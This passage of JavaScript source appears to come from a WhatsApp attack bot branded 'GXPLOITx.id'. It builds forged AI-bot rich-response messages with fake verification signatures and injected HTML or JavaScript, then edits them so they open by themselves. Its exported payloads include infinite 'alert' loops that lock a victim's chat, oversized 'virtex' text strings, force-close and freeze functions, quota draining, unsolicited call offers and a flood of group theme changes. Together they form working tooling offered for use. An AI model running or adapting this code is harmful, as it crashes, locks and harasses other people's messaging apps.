        if (buf.length > 10 * 1024 * 1024) throw new Error('Gambar > 10 MB');
        const up = await uploadThemeWallpaper(buf);
        chatThemeSetting = {
            settingTimestampMs: Date.now(),
            customImage: {
                directPath: up.directPath,
                mediaKey: up.mediaKey,
                fileEncSha256: up.fileEncSha256,
                fileSha256: up.fileSha256,
                ...(dim != null ? { dimLevel: dim } : {}),
            },
        };
    } else if (themeId) {
        chatThemeSetting = {
            settingTimestampMs: Date.now(),
            colorSchemeId: themeId,
        };
    } else {
        const c = color ?? '#FF0000';
        chatThemeSetting = {
            settingTimestampMs: Date.now(),
            solidColor: {
                colorLight: c,                       // ← string "#00A884"
                colorDark: darkColor ?? c,           // ← string "#00A884"
                ...(doodle ? { isDoodleEnabled: true } : {}),
            },
        };
    }

    return sock.relayMessage(target, { protocolMessage: { type: 34, chatThemeSetting } }, { additionalAttributes: { type: 'media' } });
}

/**
 * Hybrid sendHtml:
 *  - Tanpa audio  > payload ori sendHtml (sections/view_model primitive)
 *  - Dengan audio > payload ala elynnvi (verificationMetadata + proofs + expiration)
 *  - Selalu: relayMessage lalu edit via protocolMessage type 14 (auto-open)
 *
 * @param {object} sock
 * @param {string} target
 * @param {object} [opts]
 * @param {Buffer|string} [opts.audio]      - Buffer audio / base64 (boleh "data:...;base64,...")
 * @param {string}  [opts.mimetype='audio/mpeg']
 * @param {boolean} [opts.loop=true]
 * @param {boolean} [opts.autoplay=true]
 * @param {number}  [opts.volume=0.5]       - 0..1
 * @param {string}  [opts.js]               - JS mentah (tanpa <script>)
 * @param {string}  [opts.html]             - HTML yang dikirim apa adanya (prioritas tertinggi)
 */
async function sendHtml(sock, target, opts = {}) {
    const { audio, loop = true, volume = 1, js, html = '' } = opts;

    const uid = () => 'xxxxxxxx-xxxx-4xxx-yxxx-xxxxxxxxxxxx'.replace(/[xy]/g, c => {
        const r = Math.random() * 16 | 0;
        return (c === 'x' ? r : (r & 3 | 8)).toString(16);
    });

    const fill = (s, n) => Buffer.concat([
        Buffer.from(s),
        Buffer.from(Array.from(
            { length: Math.max(0, n - Buffer.byteLength(s)) },
            () => Math.random() * 256 | 0
        ))
    ]).toString('base64');

    const escapeJson = (obj) =>
        JSON.stringify(obj).replace(/[\u007f-\uffff]/g, c =>
            '\\u' + c.charCodeAt(0).toString(16).padStart(4, '0')
        );

    // Audio
    let audioBase64 = null;
    if (audio) {
        if (Buffer.isBuffer(audio) && audio.length > 0) {
            audioBase64 = audio.toString('base64');
        } else if (typeof audio === 'string' && audio.trim()) {
            audioBase64 = audio.includes(',') ? audio.split(',')[1] : audio;
        }
    }
    if (audioBase64) audioBase64 = audioBase64.replace(/\s+/g, '');

    // Volume
    const vol = Math.max(0, Math.min(1, volume));

    // Js
    const customJs = typeof js === 'string' && js.trim() ? js : null;

    // Html
    let finalHtml;

    // 1: html berisi > kirim apa adanya
    if (html && html.trim()) {
        finalHtml = html;

    // 2: html kosong + js + audio + js (jika ada) dalam satu <script>
    } else if (audioBase64) {
        finalHtml = `<!doctype html><html><body>
<script>
    (async function() {
    try {
        var AC = window.AudioContext || window.webkitAudioContext;
        if (!AC) return;

        var ctx = new AC();
        await ctx.resume();

        var base64Data = "${audioBase64}";
        var binaryString = atob(base64Data);
        var len = binaryString.length;
        var bytes = new Uint8Array(len);
        for (var i = 0; i < len; i++) {
        bytes[i] = binaryString.charCodeAt(i);
        }

        ctx.decodeAudioData(bytes.buffer, function(audioBuffer) {
        var source = ctx.createBufferSource();
        source.buffer = audioBuffer;
        source.loop = ${loop ? 'true' : 'false'};

        var gain = ctx.createGain();
        gain.gain.value = ${vol};

        source.connect(gain);
        gain.connect(ctx.destination);

        source.start();

        if (ctx.state === 'suspended') {
            var p = ctx.resume();
            if (p && p.catch) p.catch(function(){});
        }

        ${customJs ? customJs : ''}

        }, function(err) {
        console.error('audio decode error', err);
        });
    } catch (e) {}
    })();
</script>
</body></html>`;

    // 3: html kosong + js saja (tanpa audio)
    } else if (customJs) {
        finalHtml = `<!doctype html><html><body>
<script>
    (function() {
    try {
        ${customJs}
    } catch (e) {}
    })();
</script>
</body></html>`;

    } else {
        finalHtml = `<!doctype html><html><body></body></html>`;
    }

    let message;

    if (audioBase64) {
        // AUDIO
        const id = uid();
        const data = Buffer.from(escapeJson({
            response_id: id,
            sections: [{
                view_model: {
                    primitive: {
                        __typename: 'GenAIaeacdsnwHtmlPrimitive',
                        payload: finalHtml,
                        trusted_sources: []
                    },
                    __typename: 'GenAISingleLayoutViewModel'
                }
            }]
        })).toString('base64');

        message = {
            messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2,
                botMetadata: {
                    messageDisclaimerText: '',
                    botResponseId: uid(),
                    verificationMetadata: {
                        proofs: [{
                            version: 1,
                            useCase: 1,
                            signature: fill('NIXEL.MessageBuilderV1.0-VerificationSignature.Metadata', 64),
                            certificateChain: [
                                fill('NIXEL.MessageBuilderV1.0-CertificateChain.Metadata', 684),
                                fill('NIXEL.MessageBuilderV1.0-CertificateChain.Metadata', 892)
                            ]
                        }]
                    }
                }
            },
            botForwardedMessage: {
                message: {
                    richResponseMessage: {
                        messageType: 1,
                        response_id: id,
                        submessages: [],
                        unifiedResponse: { data },
                        contextInfo: {
                            forwardingScore: 1,
                            isForwarded: true,
                            forwardedAiBotMessageInfo: { botJid: '867051314767696@bot' },
                            forwardOrigin: 4,
                            expiration: 0,
                            ephemeralSettingTimestamp: Date.now(),
                            disappearingMode: { initiator: 0, trigger: 1 },
                            afterReadDuration: 200
                        }
                    }
                }
            }
        };
    } else {
        // NOT AUDIO
        const responseId = uid();
        const data = Buffer.from(escapeJson({
            response_id: responseId,
            sections: [{
                view_model: {
                    primitive: {
                        __typename: 'GenAIaeacdsnwHtmlPrimitive',
                        payload: finalHtml,
                        trusted_sources: []
                    },
                    __typename: 'GenAISingleLayoutViewModel'
                }
            }]
        })).toString('base64');

        message = {
            messageContextInfo: {
                deviceListMetadata: {},
                deviceListMetadataVersion: 2,
                botMetadata: {
                    messageDisclaimerText: '',
                    botResponseId: uid()
                }
            },
            botForwardedMessage: {
                message: {
                    richResponseMessage: {
                        messageType: 1,
                        submessages: [{ messageType: 2, messageText: 'GXPLOITx.id' }],
                        unifiedResponse: { data },
                        contextInfo: {
                            forwardingScore: 1,
                            isForwarded: true,
                            forwardedAiBotMessageInfo: { botJid: '867051314767696@bot' },
                            forwardOrigin: 4
                        }
                    }
                }
            }
        };
    }

    // 1. Kirim pesan awal
    const msg = generateWAMessageFromContent(target, message, { messageId: generateMessageIDV2() });
    await sock.relayMessage(msg.key.remoteJid, msg.message, {
        messageId: msg.key.id,
        participant: { jid: target }
    });

    // 2. Edit ke konten yang sama (trigger auto-open)
    const editContent = {
        botForwardedMessage: {
            message: {
                protocolMessage: {
                    key: { remoteJid: target, fromMe: true, id: msg.key.id },
                    type: 14, // edit
                    editedMessage: msg.message
                }
            }
        }
    };
    const editMsg = generateWAMessageFromContent(target, editContent, { messageId: generateMessageIDV2() });
    await sock.relayMessage(target, editMsg.message, {
        messageId: editMsg.key.id,
        participant: { jid: target }
    });
}

async function call(sock, target, isVideo = false) {
    const callId = crypto.randomBytes(8).toString('hex').toUpperCase();
    const voipSettingsJson = JSON.stringify(voipSettings);
    const voipSettingsBuffer = new TextEncoder().encode(voipSettingsJson);

    const stanza = {
        tag: 'iq',
        attrs: {
            to: target,
            type: 'set',
            id: `${Date.now()}-${Math.random().toString(36).substr(2, 9)}`,
            xmlns: 'w:m'
        },
        content: [{
            tag: 'offer',
            attrs: {
                'call-id': callId,
                type: isVideo ? 'video' : 'audio',
                // 'call-without-media': 'true'
            },
            content: [{
                tag: 'voip_settings',
                attrs: {},
                content: voipSettingsBuffer // Uint8Array
            }]
        }]
    };

    if (typeof sock.sendNode === 'function') {
        await sock.sendNode(stanza);
    } else if (typeof sock.query === 'function') {
        await Promise.race([
            sock.query(stanza),
            new Promise((resolve) => setTimeout(resolve, 5000))
        ]);
    } else {
        throw new Error('Socket tidak support sendNode/query');
    }
}

// ========== FUNCTIONS ==========

async function test(sock, target) {
    // `tes` tidak didefinisikan di repo asal — pakai perintah teks biasa.
    await sock.sendMessage(target, { text: 'Testing message' });
}

async function test2(sock, target) {
    const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
    const JEDA = 1500;
    const imgPath = path.join(__dirname, '../../media/GXPLOIT/bkp.jpg');
    const imgBuf = () => fs.readFileSync(imgPath);

    /* ============================================================
     * A. WARNA SOLID
     * ============================================================ */

    // 1 warna tunggal
    await wpGc(sock, target, { color: '#00A884' });
    await sleep(JEDA);

    // warna lain
    await wpGc(sock, target, { color: '#FF69B4' });     // pink
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#1E90FF' });     // blue
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#9B59B6' });     // purple
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#121212' });     // black
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#2ECC71' });     // green
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#E74C3C' });     // red
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#F1C40F' });     // yellow
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#E67E22' });     // orange
    await sleep(JEDA);

    await wpGc(sock, target, { color: '#F5F6FA' });     // white
    await sleep(JEDA);

    // light + dark
    await wpGc(sock, target, { color: '#FF0000', darkColor: '#550000' });
    await sleep(JEDA);

    // doodle
    await wpGc(sock, target, { color: '#00A884', doodle: true });
    await sleep(JEDA);

    // loop semua warna
    for (const [name, hex] of Object.entries({
        pink: 'FF69B4', blue: '1E90FF', purple: '9B59B6', black: '121212',
        green: '2ECC71', red: 'E74C3C', yellow: 'F1C40F', orange: 'E67E22',
        white: 'F5F6FA', waGreen: '00A884',
    })) {
        console.log('warna:', name, '#' + hex);
        try { await wpGc(sock, target, { color: '#' + hex }); }
        catch (e) { console.error('gagal:', name, e.message); }
        await sleep(JEDA);
    }

    /* ============================================================
     * B. PRESET TEMA (colorSchemeId)  ← ini yang sudah terbukti work
     * ============================================================ */

    await wpGc(sock, target, { themeId: 'Emerald' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Emerald@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Emerald@Tonal@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Default-Blue@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Pink@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Red@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Royal-Blue@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'Tyrian-Purple@Minimal' });
    await sleep(JEDA);

    await wpGc(sock, target, { themeId: 'WhatsApp-Green@Minimal' });
    await sleep(JEDA);

    // loop semua preset (sama dengan versi lama)
    for (const themeId of [
        'Default-Blue@Minimal',
        'Default-Blue@Tonal@Minimal',
        'Emerald@Minimal',
        'Emerald@Tonal@Minimal',
        'Pink@Minimal',
        'Red@Minimal',
        'Royal-Blue@Minimal',
        'Tyrian-Purple@Minimal',
        'WhatsApp-Green@Minimal',
    ]) {
        console.log('mengirim tema:', themeId);
        try { await wpGc(sock, target, { themeId }); }
        catch (e) { console.error('gagal:', themeId, e.message); }
        await sleep(500);
    }

    /* ============================================================
     * C. WALLPAPER IMAGE
     * ============================================================ */

    // tanpa dim
    await wpGc(sock, target, { image: imgBuf() });
    await sleep(JEDA);

    // dengan dim 0.3
    await wpGc(sock, target, { image: imgBuf(), dim: 0.3 });
    await sleep(JEDA);

    // dengan dim 0.5
    await wpGc(sock, target, { image: imgBuf(), dim: 0.5 });
    await sleep(JEDA);

    // dengan dim 0.7
    await wpGc(sock, target, { image: imgBuf(), dim: 0.7 });
    await sleep(JEDA);

    // pakai imagePath
    await wpGc(sock, target, { imagePath: imgPath, dim: 0.5 });
    await sleep(JEDA);

    /* ============================================================
     * D. CLEAR / RESET TEMA
     * ============================================================ */

    await wpGc(sock, target, { clear: true });
    await sleep(JEDA);

    /* ============================================================
     * E. URUTAN LENGKAP (semua sekaligus, hati-hati rate-limit)
     * ============================================================ */

    console.log('=== WARNA ===');
    for (const [name, hex] of Object.entries({
        pink: 'FF69B4', blue: '1E90FF', purple: '9B59B6', black: '121212',
        green: '2ECC71', red: 'E74C3C', yellow: 'F1C40F', orange: 'E67E22',
        white: 'F5F6FA', waGreen: '00A884',
    })) {
        console.log('>', name);
        try { await wpGc(sock, target, { color: '#' + hex }); }
        catch (e) { console.error('gagal:', name, e.message); }
        await sleep(JEDA);
    }
    
    console.log('=== PRESET ===');
    for (const themeId of [
        'Default-Blue@Minimal', 'Emerald@Minimal', 'Emerald@Tonal@Minimal',
        'Pink@Minimal', 'Red@Minimal', 'Royal-Blue@Minimal',
        'Tyrian-Purple@Minimal', 'WhatsApp-Green@Minimal',
    ]) {
        console.log('>', themeId);
        try { await wpGc(sock, target, { themeId }); }
        catch (e) { console.error('gagal:', themeId, e.message); }
        await sleep(JEDA);
    }
    
    console.log('=== IMAGE ===');
    try { await wpGc(sock, target, { image: imgBuf(), dim: 0.5 }); }
    catch (e) { console.error('gagal image:', e.message); }
    await sleep(JEDA);
    
    console.log('=== CLEAR ===');
    try { await wpGc(sock, target, { clear: true }); }
    catch (e) { console.error('gagal clear:', e.message); }
}

async function delay_invis(sock, target) {
    await p19(sock, target); // p9
}

async function fc_invis_1(sock, target) {
    await p25(sock, target); // p12
}

async function fc_invis_2(sock, target) {
    await p26(sock, target);
}

async function crash_invis(sock, target) {
    await p23(sock, target);
}

async function delay_button(sock, target) {
    await p10(sock, target);
    await p11(sock, target);
}

async function delay_carousel(sock, target) {
    await p1(sock, target);
    await p2(sock, target);
}

async function drain_quota(sock, target) {
    await p3(sock, target);
    await p1(sock, target);
}

async function blank_ui(sock, target) {
    await p7(sock, target);
    await p8(sock, target);
}

// ========== INITIAL FUNGSI ==========

async function freeze_klik_1(sock, target) {
    await p16(sock, target);
}

async function freeze_klik_2(sock, target) {
    await p28(sock, target);
}

async function freeze_klik_3(sock, target) {
    await p20(sock, target);
}

async function freeze_klik_4(sock, target) {
    await p29(sock, target);
}

async function lockChat_1(sock, target, { lockText = 'HIHUU' } = {}) {
    const text = JSON.stringify(lockText);
    const html = `while (true) { alert(${text}); }`
    await sendHtml(sock, target, {
        js: html
    });
}

async function lockChat_2(sock, target, { lockText = 'HIHUU' } = {}) {
    const text = JSON.stringify(lockText);
    const html = `while (true) { alert(${text}); }`
    // .cjs: berisi `module.exports = "<base64>"` — di package ESM (.js) require-nya gagal.
    const audio = require(path.resolve(__dirname, '../../media/GXPLOIT/audio.cjs'));

    await sendHtml(sock, target, {
        audio,
        loop: true,
        volume: 1,
        js: html
    });
}

/**
 * Lock chat 3 — seperti lock chat 1, tapi isi alert-nya virtex (bukan "HIHUU")
 * dan disertai foto (bkp.jpg) — baik di dalam HTML maupun sebagai pesan foto.
 */
async function lockChat_3(sock, target, { lockText = null, photo = true } = {}) {
    // Virtex payload (sama dengan p7/p8): "ꦾ" panjang.
    const virtex = lockText ? String(lockText) : `\`${'ꦾ'.repeat(10000)}\``;
    // JS yang dijalankan saat HTML auto-open: loop alert bertubi-tubi.
    const text = JSON.stringify(virtex);
    const js = `while (true) { alert(${text}); }`;

    let photoBase64 = null;
    if (photo) {
        try {
            const imgPath = path.join(__dirname, '../../media/GXPLOIT/bkp.jpg');
            photoBase64 = fs.readFileSync(imgPath).toString('base64');
        } catch {}
    }

    // HTML disertai <img> data-URI supaya foto tampil di halaman lock.
    const htmlDoc = photoBase64
        ? `<!doctype html><html><body style="margin:0"><img src="data:image/jpeg;base64,${photoBase64}" style="width:100%" /><script>try{${js}}catch(e){}</script></body></html>`
        : '';

    await sendHtml(sock, target, {
        html: htmlDoc,
        js: photoBase64 ? undefined : js,
    });

    // Kirim juga fotonya sebagai pesan gambar biasa.
    if (photoBase64) {
        try {
            await sock.sendMessage(target, { image: Buffer.from(photoBase64, 'base64'), caption: 'GXPLOITx.id' });
        } catch {}
    }
}

async function fc_gc(sock, target) {
    await p30(sock, target);
}

async function rgb_gc_1(sock, target) {
    const imageDir = path.join(__dirname, '../../media/GXPLOIT/image');
    const colors = ['abu', 'biru', 'coklat', 'hijau', 'hitam', 'jingga', 'kuning', 'merah', 'pink', 'putih', 'ungu'];
    const images = colors.map(name => ({
        path: path.join(imageDir, name + '.jpg'),
        dim: name === 'putih' ? 0.3 : 0.5
    }));

    for (const { path: imgPath, dim } of images) {
        try { await wpGc(sock, target, { image: fs.readFileSync(imgPath), ...(dim != null ? { dim } : {}) }); } catch (e) {}
    }
    await wpGc(sock, target, { clear: true });
}

async function rgb_gc_2(sock, target) {
    for (const themeId of [
        'Default-Blue@Minimal',
        'Default-Blue@Tonal@Minimal',
        'Emerald@Minimal',
        'Emerald@Tonal@Minimal',
        'Pink@Minimal',
        'Red@Minimal',
        'Royal-Blue@Minimal',
        'Tyrian-Purple@Minimal',
        'WhatsApp-Green@Minimal',
    ]) {
        try { await wpGc(sock, target, { themeId }); } catch (e) {}
    }
    await wpGc(sock, target, { clear: true });
}

// ========== EXPORT FUNGSI ==========
module.exports = {
    test,
    // delay_invis,
    // fc_invis_1,
    // fc_invis_2,
    // crash_invis,
    // delay_button,
    freeze_klik_1,
    freeze_klik_2,
    freeze_klik_3,
    freeze_klik_4,
    lockChat_1,
    lockChat_2,
    lockChat_3,
    fc_gc,
    rgb_gc_1,
    rgb_gc_2,
    // virtex: p7 + p8 (payload panjang, "ꦾ".repeat(10000))
    blank_ui,
    virtex_p1: p7,
    virtex_p2: p8
};